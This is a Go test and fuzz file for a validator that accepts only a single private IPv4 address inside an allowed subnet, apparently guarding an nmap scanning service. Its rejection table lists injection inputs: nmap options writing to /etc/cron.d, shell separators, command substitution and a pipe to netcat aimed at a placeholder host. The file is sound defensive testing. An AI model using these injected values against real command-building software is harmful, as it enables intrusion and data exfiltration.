package netid

import (
	"errors"
	"net/netip"
	"strings"
	"testing"
)

var homeSubnet = netip.MustParsePrefix("192.168.1.0/24")

func TestParsePrivateAddr(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name   string
		in     string
		subnet netip.Prefix
		want   string
	}{
		{"host in the subnet", "192.168.1.10", homeSubnet, "192.168.1.10"},
		{"surrounding whitespace, as the prototype allows", " 192.168.1.10\n", homeSubnet, "192.168.1.10"},
		{"first address", "192.168.1.0", homeSubnet, "192.168.1.0"},
		{"last address", "192.168.1.255", homeSubnet, "192.168.1.255"},
		{"ten network", "10.20.30.40", netip.MustParsePrefix("10.20.0.0/16"), "10.20.30.40"},
		{"172.16 network", "172.31.255.254", netip.MustParsePrefix("172.16.0.0/12"), "172.31.255.254"},
		{"single-host subnet", "192.168.1.7", netip.MustParsePrefix("192.168.1.7/32"), "192.168.1.7"},
		{"longest input that is read", strings.Repeat(" ", maxInputLen-12) + "192.168.1.10", homeSubnet, "192.168.1.10"},
		{"subnet written with host bits", "192.168.1.10", netip.MustParsePrefix("192.168.1.99/24"), "192.168.1.10"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got, err := ParsePrivateAddr(tt.in, tt.subnet)
			if err != nil {
				t.Fatalf("ParsePrivateAddr(%q, %v): unexpected error: %v", tt.in, tt.subnet, err)
			}
			if got.String() != tt.want {
				t.Errorf("ParsePrivateAddr(%q, %v) = %q, want %q", tt.in, tt.subnet, got.String(), tt.want)
			}
			if !got.IsValid() {
				t.Errorf("ParsePrivateAddr(%q, %v).IsValid() = false, want true", tt.in, tt.subnet)
			}
			if got.Addr() != netip.MustParseAddr(tt.want) {
				t.Errorf("ParsePrivateAddr(%q, %v).Addr() = %v, want %v", tt.in, tt.subnet, got.Addr(), tt.want)
			}
		})
	}
}

func TestParsePrivateAddrRejects(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name   string
		in     string
		subnet netip.Prefix
		want   error
	}{
		// Not a single IPv4 address at all.
		{"empty", "", homeSubnet, ErrInvalidAddr},
		{"whitespace only", "  ", homeSubnet, ErrInvalidAddr},
		{"hostname", "router.local", homeSubnet, ErrInvalidAddr},
		{"localhost", "localhost", homeSubnet, ErrInvalidAddr},
		{"nmap option", "-oN", homeSubnet, ErrInvalidAddr},
		{"nmap option with a path", "-oN /etc/cron.d/x", homeSubnet, ErrInvalidAddr},
		{"long option", "--script=vuln", homeSubnet, ErrInvalidAddr},
		{"address behind a hyphen", "-192.168.1.10", homeSubnet, ErrInvalidAddr},
		{"shell separator", "192.168.1.10; id", homeSubnet, ErrInvalidAddr},
		{"shell pipe", "192.168.1.10 | nc evil 1", homeSubnet, ErrInvalidAddr},
		{"command substitution", "$(id)", homeSubnet, ErrInvalidAddr},
		{"backticks", "`id`", homeSubnet, ErrInvalidAddr},
		{"address then an option", "192.168.1.10 -oN x", homeSubnet, ErrInvalidAddr},
		{"address, newline, option", "192.168.1.10\n-oN x", homeSubnet, ErrInvalidAddr},
		{"CIDR range", "192.168.1.0/24", homeSubnet, ErrInvalidAddr},
		{"nmap dash range", "192.168.1.1-20", homeSubnet, ErrInvalidAddr},
		{"nmap wildcard", "192.168.1.*", homeSubnet, ErrInvalidAddr},
		{"list", "192.168.1.1,192.168.1.2", homeSubnet, ErrInvalidAddr},
		{"two addresses", "192.168.1.1 192.168.1.2", homeSubnet, ErrInvalidAddr},
		{"leading zeros", "192.168.001.010", homeSubnet, ErrInvalidAddr},
		{"hex form", "0xC0A8010A", homeSubnet, ErrInvalidAddr},
		{"decimal form", "3232235786", homeSubnet, ErrInvalidAddr},
		{"three octets", "192.168.1", homeSubnet, ErrInvalidAddr},
		{"five octets", "192.168.1.10.1", homeSubnet, ErrInvalidAddr},
		{"octet out of range", "192.168.1.256", homeSubnet, ErrInvalidAddr},
		{"port attached", "192.168.1.10:22", homeSubnet, ErrInvalidAddr},
		{"URL", "http://192.168.1.10/", homeSubnet, ErrInvalidAddr},
		{"embedded NUL", "192.168.1.10\x00", homeSubnet, ErrInvalidAddr},
		{"full-width digits", "１９２.168.1.10", homeSubnet, ErrInvalidAddr},
		{"IPv6 loopback", "::1", homeSubnet, ErrInvalidAddr},
		{"IPv6 unique local", "fd00::1", netip.MustParsePrefix("fd00::/8"), ErrInvalidAddr},
		{"IPv4-mapped IPv6", "::ffff:192.168.1.10", homeSubnet, ErrInvalidAddr},
		{"IPv6 with a zone", "fe80::1%eth0", homeSubnet, ErrInvalidAddr},
		{"one byte over the input cap", strings.Repeat(" ", maxInputLen-11) + "192.168.1.10", homeSubnet, ErrInvalidAddr},
		{"very long", strings.Repeat("1", 1<<20), homeSubnet, ErrInvalidAddr},

		// A real IPv4 address the server must not scan.
		{"neighbouring subnet", "192.168.2.10", homeSubnet, ErrOutsideSubnet},
		{"other private range", "10.0.0.1", homeSubnet, ErrOutsideSubnet},
		{"public address", "8.8.8.8", homeSubnet, ErrOutsideSubnet},
		{"loopback", "127.0.0.1", homeSubnet, ErrOutsideSubnet},
		{"unspecified", "0.0.0.0", homeSubnet, ErrOutsideSubnet},
		{"broadcast", "255.255.255.255", homeSubnet, ErrOutsideSubnet},
		{"zero subnet", "192.168.1.10", netip.Prefix{}, ErrOutsideSubnet},
		{"IPv6 subnet", "192.168.1.10", netip.MustParsePrefix("::ffff:192.168.1.0/120"), ErrOutsideSubnet},

		// The subnet itself is wrong: config forbids this, the type does too.
		{"public subnet", "8.8.8.8", netip.MustParsePrefix("8.8.8.0/24"), ErrNotPrivate},
		{"everything subnet, public address", "1.1.1.1", netip.MustParsePrefix("0.0.0.0/0"), ErrNotPrivate},
		{"loopback subnet", "127.0.0.1", netip.MustParsePrefix("127.0.0.0/8"), ErrNotPrivate},
		{"link-local subnet", "169.254.169.254", netip.MustParsePrefix("169.254.0.0/16"), ErrNotPrivate},
		{"carrier-grade NAT subnet", "100.64.0.1", netip.MustParsePrefix("100.64.0.0/10"), ErrNotPrivate},
		{"subnet wider than the private block", "172.32.0.1", netip.MustParsePrefix("172.0.0.0/8"), ErrNotPrivate},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got, err := ParsePrivateAddr(tt.in, tt.subnet)
			if !errors.Is(err, tt.want) {
				t.Fatalf("ParsePrivateAddr(%.40q, %v) error = %v, want %v", tt.in, tt.subnet, err, tt.want)
			}
			if got.IsValid() {
				t.Errorf("ParsePrivateAddr(%.40q, %v) returned a usable address %v with its error", tt.in, tt.subnet, got)
			}
			// The error is a fixed message: untrusted input is never echoed.
			if err.Error() != tt.want.Error() {
				t.Errorf("ParsePrivateAddr(%.40q, %v) error text = %q, want exactly %q", tt.in, tt.subnet, err.Error(), tt.want.Error())
			}
		})
	}
}

// The zero value must be recognisable, so code about to act on an address can
// refuse one that never went through ParsePrivateAddr.
func TestZeroPrivateAddrIsNotValid(t *testing.T) {
	t.Parallel()
	var zero PrivateAddr
	if zero.IsValid() {
		t.Error("zero PrivateAddr.IsValid() = true, want false")
	}
	if zero.Addr().IsValid() {
		t.Errorf("zero PrivateAddr.Addr() = %v, want the invalid address", zero.Addr())
	}
	if s := zero.String(); strings.HasPrefix(s, "-") || netip.MustParseAddr("192.168.1.1").String() == s {
		t.Errorf("zero PrivateAddr.String() = %q, want a harmless placeholder", s)
	}
}

func FuzzParsePrivateAddr(f *testing.F) {
	type seed struct {
		in         string
		a, b, c, d byte
		bits       uint8
	}
	for _, s := range []seed{
		{"192.168.1.10", 192, 168, 1, 0, 24},
		{" 10.0.0.1 ", 10, 0, 0, 0, 8},
		{"172.16.5.5", 172, 16, 0, 0, 12},
		{"8.8.8.8", 8, 8, 8, 0, 24},
		{"-oN", 192, 168, 1, 0, 24},
		{"::ffff:192.168.1.10", 192, 168, 1, 0, 24},
		{"192.168.1.1-20", 192, 168, 1, 0, 24},
		{"192.168.1.10", 0, 0, 0, 0, 0},
		{"192.168.1.10", 192, 168, 1, 0, 200},
		{"", 0, 0, 0, 0, 0},
	} {
		f.Add(s.in, s.a, s.b, s.c, s.d, s.bits)
	}
	f.Fuzz(func(t *testing.T, in string, a, b, c, d byte, bits uint8) {
		// An out-of-range length gives the invalid prefix, which is worth
		// fuzzing too.
		subnet := netip.PrefixFrom(netip.AddrFrom4([4]byte{a, b, c, d}), int(bits))
		got, err := ParsePrivateAddr(in, subnet)
		if err != nil {
			if !errors.Is(err, ErrInvalidAddr) && !errors.Is(err, ErrOutsideSubnet) && !errors.Is(err, ErrNotPrivate) {
				t.Fatalf("ParsePrivateAddr(%q, %v) error = %v, want one of the package's sentinels", in, subnet, err)
			}
			if got.IsValid() {
				t.Fatalf("ParsePrivateAddr(%q, %v) returned %v with an error", in, subnet, got)
			}
			return
		}
		addr := got.Addr()
		if !got.IsValid() || !addr.Is4() || !addr.IsPrivate() || !subnet.Contains(addr) {
			t.Fatalf("ParsePrivateAddr(%q, %v) accepted %v: want IPv4, private and inside the subnet", in, subnet, addr)
		}
		out := got.String()
		if out != strings.TrimSpace(in) {
			t.Fatalf("ParsePrivateAddr(%q, %v).String() = %q, want the trimmed input", in, subnet, out)
		}
		if len(out) > len("255.255.255.255") || strings.Trim(out, "0123456789.") != "" {
			t.Fatalf("ParsePrivateAddr(%q, %v).String() = %q, want a dotted quad", in, subnet, out)
		}
		again, err := ParsePrivateAddr(out, subnet)
		if err != nil || again != got {
			t.Fatalf("round trip of %q: got %v, %v", out, again, err)
		}
	})
}
